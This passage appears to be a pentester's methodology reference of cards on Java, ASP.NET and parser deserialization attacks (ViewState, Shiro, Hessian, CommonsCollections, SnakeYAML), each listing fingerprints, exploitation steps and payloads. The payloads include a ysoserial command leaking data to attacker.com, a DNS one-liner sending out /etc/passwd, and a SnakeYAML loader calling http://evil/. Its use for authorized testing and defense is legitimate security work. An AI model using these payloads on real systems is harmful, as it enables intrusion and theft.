- Still highly relevant 2025-2026: MS Feb 2025 disclosed-key abuse, Mandiant Sept 2025 Sitecore sample-key pre-auth RCE, SANS Aug 2025 SharePoint machine-key dumping


## Related
- exploiting-__viewstate-parameter.md (recovering/guessing keys)
- basic-.net-deserialization-objectdataprovider-gadgets
- microsoft-sharepoint.md

---

<!-- card:exploiting-__viewstate-parameter.md -->
### ▸ ASP.NET __VIEWSTATE Deserialization RCE
*source: `methodology/cards/vuln/exploiting-__viewstate-parameter.md`*

# ASP.NET __VIEWSTATE Deserialization RCE

`pentesting-web/deserialization/exploiting-__viewstate-parameter.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/exploiting-__viewstate-parameter.md)

> When ASP.NET ViewState is unprotected, or the MAC/encryption machineKey is known/leaked/hard-coded, an attacker forges a signed __VIEWSTATE gadget that deserializes to RCE as the IIS worker (w3wp.exe).

## Fire when you see (fingerprints)
- Hidden form field __VIEWSTATE (base64) in HTML responses
- __VIEWSTATEGENERATOR and __VIEWSTATEENCRYPTED hidden fields
- Split ViewState fields __VIEWSTATEFIELDCOUNT, __VIEWSTATE1, __VIEWSTATE2
- ASP.NET resource URLs WebResource.axd / ScriptResource.axd
- Error text 'The state information is invalid for this page and might be corrupted'
- IIS / ASP.NET stack (.aspx pages), SharePoint /_layouts/15/ToolPane.aspx
- Appliances: Gladinet CentreStack/Triofox /portal/loginpage.aspx


## Detection
- Capture a request with __VIEWSTATE in Burp; determine if MAC-protected (EnableViewStateMac) and/or encrypted (ViewStateEncryptionMode)
- Run badsecrets --url https://target/page.aspx to carve response and test __VIEWSTATE/__VIEWSTATEGENERATOR against known machineKey corpus
- At scale: bbot -f subdomain-enum -m badsecrets -t target
- Test WebResource.axd/ScriptResource.axd (ASPNET_Resource) tokens when no __VIEWSTATE is rendered
- Reassemble split ViewState parts in order before manual testing (badsecrets auto-handles __VIEWSTATEFIELDCOUNT)


## Exploitation
- Case 1 (no MAC, no encryption): ysoserial.net -p ViewState -g TypeConfuseDelegate / TextFormattingRunProperties, no key needed
- Case 1.5: server omits __VIEWSTATE field but adding it to request body with ysoserial payload still executes
- Case 2 (<4.5, MAC on, no encryption): recover validationKey via Blacklist3r/Badsecrets then forge with --validationkey/--validationalg
- Case 3 (<4.5, encryption on): need machineKey to encrypt; prior to 4.5 can REMOVE __VIEWSTATEENCRYPTED and send unencrypted payload
- Case 4 (>=4.5): all combos need machineKey (validation + decryption keys)
- Key exfil via reflection: upload/exec ASPX that calls MachineKeySection.GetApplicationConfig to dump ValidationKey|DecryptionKey|Algorithm|CompatibilityMode (SharePoint ToolShell)
- Recycled/leaked <machineKey> spray across farm nodes


## Escalation
- Forged ViewState deserialization -> RCE as w3wp.exe (IIS worker), OOB request leaks $env:UserName
- Embed disk-resident loaders (PrintNotifyPotato, ShadowPad) in payload
- Lateral pivot: replay the same <machineKey> across sibling SharePoint/IIS nodes that never rotated keys
- One leaked key pair -> compromise every tenant/node reusing it (internet-scale for hard-coded appliance keys)


## Bypasses
- Remove __VIEWSTATEENCRYPTED param (.NET <4.5) to submit unencrypted payload even when ViewStateEncryptionMode=Always
- Set AspNetEnforceViewStateMac=0 registry disables MAC entirely
- --viewstateuserkey=<value> to defeat ViewStateUserKey CSRF defense
- Use --path/--apppath (real page/app paths) instead of --generator for .NET 4.5+; --generator only for <=4.0 legacy
- --minify and --islegacy ysoserial flags for modern/legacy targets


## Payloads
```
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName" --generator=CA0B0334 --validationalg="SHA1" --validationkey=<KEY>
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "calc.exe" --validationkey=ACC97055... --validationalg=SHA1 --decryptionkey=1FB1DEBB... --decryptionalg=AES --generator=24D41AAB --minify | curl -d "__VIEWSTATE=$(cat -)" http://victim/portal/loginpage.aspx
curl -d "__VIEWSTATE=<PAYLOAD>" https://victim/_layouts/15/ToolPane.aspx
ASPX reflection stub: MachineKeySection.GetApplicationConfig -> Response.Write ValidationKey|DecryptionKey|Decryption|CompatibilityMode
badsecrets --url https://target/content/default.aspx
```


## Tools
- ysoserial.net (https://github.com/pwntester/ysoserial.net)
- Blacklist3r / AspDotNetWrapper.exe (NotSoSecure)
- badsecrets (blacklanternsecurity, Python)
- BBOT badsecrets module


## Notes
- CVE-2025-53770/53771 SharePoint 'ToolShell' mass-exploited the key-exfil reflection primitive in 2025
- CVE-2025-30406 Gladinet CentreStack/Triofox shipped static hard-coded machineKeys -> unauth ViewState forge on login page
- Microsoft Feb 2025: mass exploitation of sites reusing publicly disclosed machineKeys from gists/blogs
- Success often returns 500 Internal Server Error while OOB request still fires


## Diagrams to review (not in text)
- `https://user-images.githubusercontent.com/24899338/227028780-950d067a-4a01-481f-8e11-41fabed1943a.png` — Badsecrets/BBOT output screenshot showing detected machineKey; prose describes the workflow but not the exact on-screen result
  https://user-images.githubusercontent.com/24899338/227028780-950d067a-4a01-481f-8e11-41fabed1943a.png
- `https://user-images.githubusercontent.com/24899338/227043316-13f0488f-5326-46cc-9604-404b908ebd7b.png` — Badsecrets URL-mode output for Case 4; shows carved page/key result a reader should inspect
  https://user-images.githubusercontent.com/24899338/227043316-13f0488f-5326-46cc-9604-404b908ebd7b.png
- `https://notsosecure.com/sites/all/assets/group/nss_uploads/2019/06/4.2.png` — NotSoSecure diagram/screenshot of successful ViewState exploitation for Test Case 3/4
  https://notsosecure.com/sites/all/assets/group/nss_uploads/2019/06/4.2.png


## Related
- exploiting-__viewstate-knowing-the-secret.md
- network-services-pentesting/pentesting-web/microsoft-sharepoint.md
- deserialization

---

<!-- card:java-apache-shiro-rememberme.md -->
### ▸ Apache Shiro rememberMe Cookie Deserialization
*source: `methodology/cards/vuln/java-apache-shiro-rememberme.md`*

# Apache Shiro rememberMe Cookie Deserialization

`pentesting-web/deserialization/java-apache-shiro-rememberme.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-apache-shiro-rememberme.md)

> Apache Shiro decrypts and Java-deserializes the AES-encrypted base64 rememberMe cookie BEFORE authentication; with a known/forged AES key an attacker injects an arbitrary object graph for pre-auth RCE via a classpath gadget chain.

## Fire when you see (fingerprints)
- Cookie named rememberMe (or any long Base64 cookie) answered by the server with Set-Cookie: rememberMe=deleteMe; Max-Age=0 -> identifies Shiro
- Set-Cookie rememberMe=deleteMe pattern (deleteMe oracle)
- Java web app; principals stored AES-encrypted + Base64 in cookie
- Cookie structure: 16-byte IV + ciphertext (+16-byte GCM tag), Base64-encoded


## Detection
- Fingerprint: send Cookie: rememberMe=x on a page that does NOT log you in (onSuccessfulLogin also forgets prior identity) -> response rememberMe=deleteMe confirms Shiro
- Cookie name may be customized — also look for other long Base64 cookies answered with <name>=deleteMe
- deleteMe triggered whenever reading remembered principals throws any RuntimeException (onRememberedPrincipalFailure -> forgetIdentity)


## Exploitation
- Build a rememberMe value by encrypting a serialized Java object with the AES key (CBC <=1.4.1 PKCS5, GCM >=1.4.2) -> prepend 16-byte IV -> base64
- Key oracle: encrypt a serialized empty org.apache.shiro.subject.SimplePrincipalCollection with each candidate key in BOTH CBC and GCM; wrong key fails decryption (deleteMe), right key with non-PrincipalCollection fails cast (deleteMe), right key with valid SimplePrincipalCollection raises NO exception -> deleteMe DISAPPEARS = that is the key (only deserializes a Shiro class, safe)
- Deserialization proof: with key, encrypt a URLDNS payload -> DNS hit on unique label proves deserialization with no gadget library needed
- Enumerate classpath gadget libs with GadgetProbe, then send command-execution gadget chain (only with explicit approval)


## Escalation
- Known key + classpath gadget chain -> pre-auth RCE
- URLDNS proof -> GadgetProbe gadget-library fingerprint -> targeted gadget chain -> RCE


## Bypasses
- Hardcoded default key kPH+bIxk5D2deZiIxcaaaA== (SHIRO-550 / CVE-2016-4437, fixed 1.2.5) — forge cookie with no key knowledge needed
- Test lists of public/leaked keys, not only the default (apps copy cipherKey from examples; leaked shiro.ini / Spring config / decompiled JAR / public repo exposes it)
- Padding oracle CVE-2019-12422 (default rememberMe config before Shiro 1.4.2, CBC) forges valid ciphertext WITHOUT the key
- Try both CBC (<=1.4.1) and GCM (>=1.4.2) modes when testing a key


## Payloads
```
DEFAULT_CIPHER_KEY_BYTES = Base64.decode("kPH+bIxk5D2deZiIxcaaaA==")
python3 shiro_cookie.py <base64-key> payload.ser [cbc|gcm]  -> prints rememberMe=<base64(IV+ct[+tag])>
Empty SimplePrincipalCollection serialized -> key-oracle probe (deleteMe disappears on correct key)
```


## Tools
- ysoserial (gadget chains)
- pycryptodome (cookie-building script)
- URLDNS gadget (deserialization proof)


## Notes
- Since Shiro 1.2.5 an unconfigured manager calls generateNewKey() so the key is random per start — but explicitly-set/copied keys and padding oracle remain
- Cipher mode depends on version: up to 1.4.1 CBC+PKCS5, 1.4.2+ GCM
- Only send command-execution chains with explicit approval


## Related
- basic-java-deserialization-objectinputstream-readobject.md
- java-dns-deserialization-and-gadgetprobe.md (URLDNS + GadgetProbe)
- pentesting-web/deserialization/ (Java deserialization index)

---

<!-- card:java-dns-deserialization-and-gadgetprobe.md -->
### ▸ Java URLDNS Deserialization Detection & GadgetProbe
*source: `methodology/cards/vuln/java-dns-deserialization-and-gadgetprobe.md`*

# Java URLDNS Deserialization Detection & GadgetProbe

`pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md)

> Detect Java native-deserialization sinks and fingerprint the target classpath out-of-band: a dependency-free URLDNS gadget triggers a DNS lookup on deserialize, and GadgetProbe extends it to test for specific gadget classes before attempting a full RCE chain.

## Fire when you see (fingerprints)
- Java serialization magic bytes in requests/responses: hex AC ED 00 05 or base64 prefix rO0AB
- Serialized blobs in cookies, hidden form fields, Authorization/ViewState-like params, RMI/JMX/custom TCP framing
- App built on Java that calls ObjectInputStream.readObject on attacker-reachable data
- Content-Type application/x-java-serialized-object


## Detection
- Send a URLDNS payload (HashMap<URL,String> key) with a unique Collaborator hostname; a DNS callback proves the stream was deserialized far enough to hash the key
- Java Deserialization Scanner (Burp) passively flags serialization magic bytes; actively probes with sleep/CPU-delay/DNS checks
- GadgetProbe differential workflow: validate insertion point with plain URLDNS, probe known-positive (java.lang.String), probe known-negative (random class), only then enumerate third-party gadget classes
- Use fresh callback hostnames per test to avoid resolver-cache ambiguity


## Exploitation
- URLDNS: put a URL object as HashMap key; HashMap.readObject -> hash(key) -> URL.hashCode -> handler resolves host -> DNS query
- Reset cached hashCode field to -1 via reflection so the receiving JVM recomputes (requires --add-opens java.base/java.net=ALL-UNNAMED on Java 9+ for the generator)
- GadgetProbe: Javassist builds an empty class with target FQCN, serializes its Class object before the URL key in a LinkedHashMap; insertion order is an oracle for class resolvability
- Non-HTTP transport: use GadgetProbe as a library, writeObject the probe with protocol-specific framing
- DNS exfiltration after a real RCE chain lands: hex-encode command output into 31-byte chunks and resolve each as a DNS label


## Escalation
- URLDNS callback (proof of deserialization) -> GadgetProbe classpath fingerprint -> select viable ysoserial gadget chain -> RCE
- Correlate class hits with JDK + full dependency-version matrix (Gadgecy) to confirm a chain is actually viable
- DNS-label exfil channel for blind command output


## Bypasses
- URLDNS is dependency-free, bypassing the need for Commons Collections on the classpath for the detection step
- Note defenses: JEP 290 ObjectInputFilter (Java 9) and JEP 415 context filters (Java 17) can suppress the signal


## Payloads
```
String url="http://xxx.burpcollaborator.net"; HashMap<URL,String> ht=new HashMap<>(); URL u=new URL(null,url,silentHandler); ht.put(u,url); // then reflect hashCode field = -1
GadgetProbe gp=new GadgetProbe("oast.example"); Object probe=gp.getObject("org.apache.commons.collections.functors.InvokerTransformer");
(i=0;tar zcf - /etc/passwd | xxd -p -c 31 | while read line; do host $line.$i.<id>.burpcollaborator.net;i=$((i+1)); done)
```


## Tools
- ysoserial (URLDNS + full gadget chains)
- GadgetProbe (BishopFox, Burp Extender; Copy Detect Library Wordlist / Detect Library Versions)
- Java Deserialization Scanner (Burp App Store, passive+active)
- Javassist (used internally by GadgetProbe)
- Gadgecy (compare JAR hashes / pom.xml vs validated chain versions)
- host / xxd (DNS exfil)


## Notes
- A URLDNS/GadgetProbe callback proves deserialization and/or class RESOLVABILITY only - NOT that the class is Serializable or that a full RCE chain is exploitable
- No callback is ambiguous: could be absent class, DNS egress block, caching, serialization filters, or incompatible metadata - use multiple controlled probes
- URL.hashCode may not trigger DNS every invocation due to URL-object and resolver caching; the reset-to-minus-1 trick forces recomputation
- Only test active deserialization probes against authorized systems - they trigger real gadget side effects


## Diagrams to review (not in text)
- `../../images/intruder4 (1) (1).gif` — Animated GIF of the GadgetProbe Burp Intruder workflow; open to see the payload-processor ordering and results tab usage not fully restated in text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/intruder4 (1) (1).gif
- `../../images/3-1.png` — Screenshot of Deserialization Scanner Manual Testing tab / insertion-point selection; procedural, aids reproduction
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/3-1.png
- `../../images/4.png` — Screenshot of Deserialization Scanner Exploiting tab (select gadget chain + command + Attack button); procedural
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/4.png


## Related
- ysoserial gadget chains
- JEP 290 / JEP 415 deserialization filtering

---

<!-- card:java-hessian-burlap-amf-deserialization.md -->
### ▸ Java Hessian, Burlap & AMF Deserialization
*source: `methodology/cards/vuln/java-hessian-burlap-amf-deserialization.md`*

# Java Hessian, Burlap & AMF Deserialization

`pentesting-web/deserialization/java-hessian-burlap-amf-deserialization.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-hessian-burlap-amf-deserialization.md)

> Non-native Java object formats (Hessian/Burlap binary+XML RPC, AMF Flash/Flex remoting) rebuild attacker object graphs from the POST body without readObject(), letting marshalsec gadget chains reach JNDI/JRMP and RCE.

## Fire when you see (fingerprints)
- Content-Type: application/x-hessian request/response
- 500 error with com.caucho.hessian stack frames
- Error string: 'HessianServiceExporter only supports POST requests' (non-POST to exporter)
- Error: "Expected 'H'/'C' (Hessian 2.0) or 'c' (Hessian 1.0) in hessian input"
- Spring Remoting HessianServiceExporter / HessianServiceExporter endpoints
- Caucho Resin, TomEE/OpenEJB, Alibaba Citrus servers
- AMF: Content-Type: application/x-amf POST
- BlazeDS AMF channel URL /{context.root}/messagebroker/amf
- ColdFusion AMF gateway /flex2gateway/amf
- Service/channel URLs embedded in .swf, desktop/mobile clients, JS, Spring config
- GraniteDS, Flamingo, WebORB, Red5, Adobe ColdFusion (AMF stacks)


## Detection
- Spring Hessian exporter answers non-POST with 'HessianServiceExporter only supports POST requests'
- Send body not starting with H/C/c → 500 naming com.caucho.hessian = Hessian endpoint confirmed
- AMF: a non-AMF browser GET is not processed (only redirects if redirect-url configured)
- Send harmless CommandMessage operation 5 (CLIENT_PING_OPERATION) to probe AMF channel
- Extract service/channel URLs from .swf clients (channel URLs are configurable)
- OOB confirmation: incoming LDAP/DNS connection proves a gadget ran; URLDNS over JRMP confirms ObjectInputStream without running commands


## Exploitation
- Hessian/Burlap: nested properties unmarshalled with arbitrary types (Serializable check only on marshal, not unmarshal); objects built via sun.misc.Unsafe so gadgets fire via hashCode()/equals() during map rebuild
- Generate payload with marshalsec Hessian or Burlap marshaller, run marshalsec.jndi.LDAPRefServer on attacker host, place object as Hessian call argument via Hessian2Output.call(method,args) (Hessian 2.0 call starts with 'C')
- AMF three bug classes (Code White VU#307983): (1) XXE parsing AMFX XML variant; (2) bean-style creation — any class with public default ctor instantiated and public setters called with attacker values; (3) escalation to Java serialization via Externalizable — sun.rmi.server.UnicastRef opens JRMP to attacker whose reply is read with ObjectInputStream → ysoserial chains apply
- ColdFusion: Code White ColdFusionPwn wraps a ysoserial chain into an AMF packet POSTed to /flex2gateway/amf (CVE-2017-3066)
- Other BlazeDS: marshalsec BlazeDSAMF3 / BlazeDSAMFX marshaller with UnicastRef pointing at attacker JRMP listener


## Escalation
- JNDI lookup → remote class load → RCE (JDK & local-gadget dependent; see JNDI exploitation constraints)
- JRMP listener answers UnicastRef connection with a ysoserial chain → full RCE


## Bypasses
- Hessian/Burlap bypass Serializable restriction because the interface check runs only at marshalling time
- AMF Externalizable path escalates a restricted bean-creation format back into full native ObjectInputStream deserialization


## Payloads
```
Hessian/Burlap gadgets: SpringPartiallyComparableAdvisorHolder, SpringAbstractBeanFactoryPointcutAdvisor, Rome, XBean, Resin
BlazeDS gadgets: UnicastRef (JDK only), C3P0WrapperConnPool, SpringPropertyPathFactory (JdbcRowSetImpl does NOT work — RowSet handled specially)
AMF probe: CommandMessage operation 5 (CLIENT_PING_OPERATION)
```


## Tools
- marshalsec (Hessian, Burlap, BlazeDSAMF3, BlazeDSAMFX marshallers + marshalsec.jndi.LDAPRefServer)
- ysoserial
- Code White ColdFusionPwn
- JRMP listener


## Notes
- BlazeDS 4.7.3+ enables ClassDeserializationValidator allowlist and disables XML deserialization by default — target older versions
- Whether JNDI/JRMP turns into RCE depends on JDK version and available local gadgets


## Related
- JNDI injection / Log4Shell (jndi-java-naming-and-directory-interface-and-log4shell.md)
- XXE (xxe-xee-xml-external-entity.md)
- Java DNS deserialization / URLDNS GadgetProbe
- ysoserial native Java deserialization

---

<!-- card:java-jsf-viewstate-.faces-deserialization.md -->
### ▸ Java JSF ViewState Deserialization
*source: `methodology/cards/vuln/java-jsf-viewstate-.faces-deserialization.md`*

# Java JSF ViewState Deserialization

`pentesting-web/deserialization/java-jsf-viewstate-.faces-deserialization.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-jsf-viewstate-.faces-deserialization.md)

> A JSF application that stores view state client-side in javax.faces.ViewState without effective integrity protection lets an attacker submit a malicious serialized object graph that reaches classpath gadget classes and executes code during server-side deserialization.

## Fire when you see (fingerprints)
- Hidden form field named `javax.faces.ViewState` in HTML responses
- ViewState value that base64-decodes to a Java serialized object (magic bytes `rO0` / `\xac\xed`)
- `.faces`, `.xhtml`, `.jsf`, or `.jsp` URL extensions / Faces Servlet mappings
- `faces.ViewState` or `com.sun.faces`/MyFaces artifacts (Mojarra, Apache MyFaces)
- `javax.faces` or `jakarta.faces` references, JSF-specific error pages/stack traces
- Client-side state saving configured (STATE_SAVING_METHOD=client)


## Detection
- Locate the `javax.faces.ViewState` parameter in forms and inspect its value
- Base64-decode the ViewState; a raw Java serialized stream (starts with `rO0AB`) indicates client-side state saving without encryption
- Determine JSF implementation (Mojarra vs MyFaces) and its state-saving / crypto configuration
- Check whether the ViewState is cryptographically protected (signed/encrypted) or accepted unauthenticated
- Hunt for exposed configuration material (web.xml, faces-config, secret keys) that reveals the MAC/encryption key used to protect ViewState


## Exploitation
- Craft a malicious serialized Java object graph targeting gadget classes present on the server classpath
- Submit the crafted object as the javax.faces.ViewState value so it is deserialized server-side, reaching a gadget chain -> RCE
- Where ViewState is protected but the signing/encryption key is recoverable from exposed config, reproduce a validly-protected ViewState carrying the gadget payload (the Arkham/HTB scenario)


## Escalation
- Deserialization gadget chain -> remote code execution on the JSF server
- RCE severity gated by JSF implementation, state-saving mode, crypto protection, and available classpath gadgets


## Bypasses
- Recover the ViewState MAC/encryption key from exposed configuration material to forge a cryptographically-valid (signed/encrypted) ViewState, defeating integrity protection


## Payloads
```
javax.faces.ViewState=<base64 of ysoserial-generated serialized gadget object>
```


## Tools
- ysoserial (generate Java deserialization gadget payloads)


## Notes
- Exploitability is conditional: depends on JSF implementation, state-saving configuration (client vs server), presence/absence of crypto protection, and gadgets on the classpath
- Reference [1]: alphabot.com 'Misconfigured JSF ViewStates can lead to severe RCE vulnerabilities' - affected configs and mitigations
- Reference [2]: 0xRick Arkham HackTheBox writeup - practical case where exposed config let a protected ViewState be reproduced


## Related
- pentesting-web/deserialization (Java deserialization / ysoserial gadget chains)

---

<!-- card:java-signedobject-gated-deserialization.md -->
### ▸ Java SignedObject-Gated Deserialization + Pre-auth Reachability via Error Handlers (GoAnywhere CVE-2025-10035)
*source: `methodology/cards/vuln/java-signedobject-gated-deserialization.md`*

# Java SignedObject-Gated Deserialization + Pre-auth Reachability via Error Handlers (GoAnywhere CVE-2025-10035)

`pentesting-web/deserialization/java-signedobject-gated-deserialization.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-signedobject-gated-deserialization.md)

> A guarded Java deserialization pattern where a ValidatingObjectInputStream restricts the outer type to java.security.SignedObject and a signature-verify gate protects the inner gadget chain; exploitation hinges on a private key / signing oracle, while error-handler flows can make the sink pre-auth reachable by minting session tokens for unauthenticated users.

## Fire when you see (fingerprints)
- HTTP endpoint that processes an attacker-supplied byte[] expected to be a serialized SignedObject
- Use of ValidatingObjectInputStream / custom adapter constraining outer type to SignedObject or byte[]
- SignedObject.getObject() call materializing an inner object (gadget sink, e.g. CommonsBeanutils1)
- JSF (.xhtml) pages with javax.faces.ViewState; error handler servlets performing privileged actions
- GoAnywhere MFT: /goanywhere/lic/accept/<GUID>, /goanywhere/license/Unlicensed.xhtml, ASESSIONID cookie, bundle=<...> redirect param
- stack-trace frames: java.security.SignedObject.getObject, com.linoma.license.gen2.BundleWorker.verify


## Detection
- Impact-less reachability probe: GET /goanywhere/license/Unlicensed.xhtml/x?javax.faces.ViewState=x&GARequestAction=activate
- Unpatched => 302 Location to my.goanywhere.com/lic/request?bundle=... plus Set-Cookie: ASESSIONID=...
- Patched => redirect without bundle (no token generation)
- Blue-team: watch logs for readObject -> SignedObject.getObject -> BundleWorker.verify/unbundle chain


## Exploitation
- Error path: hit Unlicensed.xhtml with trailing junk + invalid JSF ViewState to trigger AdminErrorHandlerServlet, which calls generateLicenseRequestToken(session) and redirects with signed bundle
- Decrypt bundle offline (hard-coded keys) to recover GUID
- Keep same session cookie and POST /goanywhere/lic/accept/<GUID> with attacker-controlled bundle bytes, reaching the SignedObject sink pre-auth
- RCE requires delivering a correctly signed SignedObject wrapping a malicious gadget inner object


## Escalation
- Pre-auth reach of deserialization sink
- RCE only with: matching private key compromise, a signing oracle (coerce vendor/license server to sign attacker content), or an alternate path that deserializes the inner object without enforcing verify()


## Bypasses
- Error-handler inadvertently mints and attaches a session-bound license-request token to an unauthenticated session, bypassing the apparent auth requirement
- Invalid javax.faces.ViewState routes into a privileged JSF error handler


## Payloads
```
GET /goanywhere/license/Unlicensed.xhtml/watchTowr?javax.faces.ViewState=watchTowr&GARequestAction=activate
POST /goanywhere/lic/accept/<GUID> with Cookie: ASESSIONID=<value> and body bundle=<attacker-controlled-bytes>
```


## Tools
- ysoserial (CommonsBeanutils1 inner gadget)
- offline bundle decryptor using hard-coded keys


## Notes
- Signature verification against a product-baked public key prevented researchers from reaching inner gadget deserialization; absent key/oracle, the sink is not exploitable to RCE
- key version controls sig algorithm (SHA1withDSA vs SHA512withRSA)
- Recurring pre-auth pattern: break into error handlers that perform privileged actions / set security-relevant session attributes
- Fixed in GoAnywhere MFT 7.8.4 and Sustain 7.6.3 (hardened inner deserialization + removed error-handler token generation)


## Related
- pentesting-web/deserialization/README.md
- JEP 290 / ObjectInputFilter
- CVE-2025-10035

---

<!-- card:java-transformers-to-rutime-exec-payload.md -->
### ▸ CommonsCollections1 Java Transformer Gadget Chain (Runtime.exec / Thread.sleep)
*source: `methodology/cards/vuln/java-transformers-to-rutime-exec-payload.md`*

# CommonsCollections1 Java Transformer Gadget Chain (Runtime.exec / Thread.sleep)

`pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md)

> Explains how the Apache Commons Collections ChainedTransformer + LazyMap gadget turns a Java deserialization sink into arbitrary Runtime.exec() RCE (or a Thread.sleep time-delay oracle).

## Fire when you see (fingerprints)
- Java app accepting serialized objects (base64 blobs beginning rO0AB / 0xAC 0xED 0x00 0x05)
- Apache Commons Collections 3.1 on the classpath (commons-collections jar)
- ViewState, RMI, JMX, JNDI, HTTP body/cookie carrying Java serialized data
- InvokerTransformer / ConstantTransformer / LazyMap / ChainedTransformer / AnnotationInvocationHandler classes present


## Detection
- Send the Thread.sleep variant (ConstantTransformer(Thread.class)->getMethod sleep->invoke 7000L) and measure response delay to confirm a blind/vulnerable endpoint
- Identify serialized Java object entry points (magic bytes AC ED 00 05 / base64 rO0)


## Exploitation
- Build a ChainedTransformer array of transformers: (1) ConstantTransformer(Runtime.class), (2) InvokerTransformer getMethod->getRuntime, (3) InvokerTransformer invoke(null) to obtain Runtime instance, (4) InvokerTransformer exec(command)
- Decorate a HashMap with LazyMap.decorate(map, chainedTransformer); the factory stores the chain
- Trigger with lazyMap.get('anything') -> LazyMap.get calls factory.transform -> walks each transformer feeding output to next, equivalent to ((Runtime)Runtime.class.getMethod("getRuntime").invoke(null)).exec(cmd)
- ysoserial CommonsCollections1 wraps the decorated map in AnnotationInvocationHandler so deserialization itself reaches the map and fires the chain


## Escalation
- Swap exec command for arbitrary OS command -> full RCE as the service account
- Use Thread.sleep gadget as a safe blind confirmation before weaponizing


## Payloads
```
String[] command = {"calc.exe"}; ConstantTransformer(Runtime.class) + InvokerTransformer(getMethod/getRuntime) + InvokerTransformer(invoke) + InvokerTransformer(exec,command) -> ChainedTransformer -> LazyMap.decorate -> get()
Thread.sleep variant: ConstantTransformer(Thread.class) + InvokerTransformer(getMethod,sleep,Long.TYPE) + InvokerTransformer(invoke,null,7000L)
```


## Tools
- ysoserial (frohoff) - CommonsCollections1 payload generator


## Notes
- The gadget code alone only builds the chain; the real deserialization trigger is AnnotationInvocationHandler in ysoserial
- More blind-deserialization Commons gadgets at deadcode.me blog (2016)


## Related
- Java deserialization
- ysoserial gadget chains

---

<!-- card:json-xml-yaml-hacking.md -->
### ▸ JSON, XML, and YAML Hacking and Issues
*source: `methodology/cards/vuln/json-xml-yaml-hacking.md`*

# JSON, XML, and YAML Hacking and Issues

`pentesting-web/json-xml-yaml-hacking.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/json-xml-yaml-hacking.md)

> Parser-differential and unsafe-deserialization attacks across JSON/XML/YAML — mismatched interpretation between services bypasses authz/escalates privilege, and unsafe YAML/library bugs yield RCE or DoS.

## Fire when you see (fingerprints)
- Multi-service architecture where a proxy/policy engine/signature verifier and backend parse the same JSON/XML/YAML independently (e.g. Go proxy + Python authZ)
- Go backend using encoding/json (v1 case-insensitive + last-duplicate-wins semantics)
- Struct-based unmarshaling into objects with sensitive fields (IsAdmin, Password, role)
- SnakeYAML org.yaml:snakeyaml < 2.0 (Spring-Boot, Jenkins); endpoints that YAML-load user input
- libyaml <=0.2.5 bindings; RapidJSON < patched commit 8269bc2
- Content-type/parser confusion: endpoint accepts Accept: application/json but an XML parser still parses the body
- Trust boundaries that re-parse or re-serialize a payload between a gateway and a downstream service


## Detection
- Enumerate exported struct fields an app did not intend attacker to set (missing json tag = still parsed; wrong `json:"-,omitempty"` makes key `-` settable)
- Send duplicate object names across every trust boundary and observe which value each component acts on
- Send case-variant / Unicode simple-fold keys (long-s vs s, Kelvin sign vs K) and observe field matching
- Craft polyglot payloads valid as JSON+XML+YAML and compare which value each parser resolves
- Probe duplicate-name / malformed-UTF8 rejection to fingerprint encoding/json v1 vs v2 behavior per service
- Differential-fuzz parser chains with Crossy; replay exact raw bytes through the real gateway+backend (reserialization may erase the differential)


## Exploitation
- Mass-assignment via unmarshaling unexpected data: {"Username":"admin"} into untagged field; {"-":true} into wrongly-tagged IsAdmin
- Duplicate-key differential: {"action":"UserAction","action":"AdminAction"} — Go last-wins yields AdminAction while another parser keeps first/rejects
- Case-insensitive match differential: {"AcTiOn":"AdminAction"} matches Go struct field Action; Unicode fold keys (Uſername -> Username)
- Cross-service mismatch: {"action":"UserAction","AcTiOn":"AdminAction"} — Python authZ sees UserAction (allows), Go executes AdminAction
- Data-format confusion / polyglot: embed XML inside a JSON string field that a confused XML parser parses anyway (CVE-2020-16250 Vault AWS auth identity spoofing)
- SnakeYAML unsafe construction instantiates arbitrary Java classes via global tags -> RCE (CVE-2022-1471)


## Escalation
- Bypass authorization -> privilege escalation -> sensitive-data exfiltration when security check and business logic disagree about the same object
- YAML gadget -> arbitrary Java class instantiation -> remote code execution (needs compatible ScriptEngine/gadget on classpath or remote)
- Parser integer under/overflow (RapidJSON) -> elevation-of-privilege in apps opening crafted files; libyaml double-free -> DoS/heap exploitation
- Migration hazard: v2 gateway rejects input a v1 downstream accepts — exploit the gap at trust boundaries


## Bypasses
- Case-insensitive + last-duplicate-wins Go v1 semantics to smuggle an admin value past a case-sensitive authZ parser
- Unicode simple-fold key equivalents to match a field a filter did not expect
- Format confusion: supply JSON content-type but hide an XML payload the XML parser trusts
- Reserialization between parsers can erase a differential — send raw bytes to both parsers directly


## Payloads
```
{"Username": "admin"} // untagged field still parsed
{"-": true} // exploits json:"-,omitempty" misuse
{"action":"UserAction", "action":"AdminAction"} // Go last-wins -> AdminAction
{"AcTiOn":"AdminAction"} // Go case-insensitive match to Action
{"Uſername":"admin"} // Unicode simple-fold long-s collides with s
{"action":"Action_1","AcTiOn":"Action_2","ignored":"<?xml version=\"1.0\"?><Action>Action_3</Action>"} // JSON->Action_2, YAML->Action_1, XML->Action_3
!!javax.script.ScriptEngineManager [ !!java.net.URLClassLoader [[ !!java.net.URL ["http://evil/"] ] ] ] // SnakeYAML <2.0 RCE
v2 duplicate-name probe: json.Unmarshal([]byte(`{"role":"user","role":"admin"}`),&dst) // err!=nil under encoding/json/v2
```


## Tools
- Crossy (github.com/j-moeller/crossy) — cross-language coverage-guided differential JSON-parser testing in isolated containers
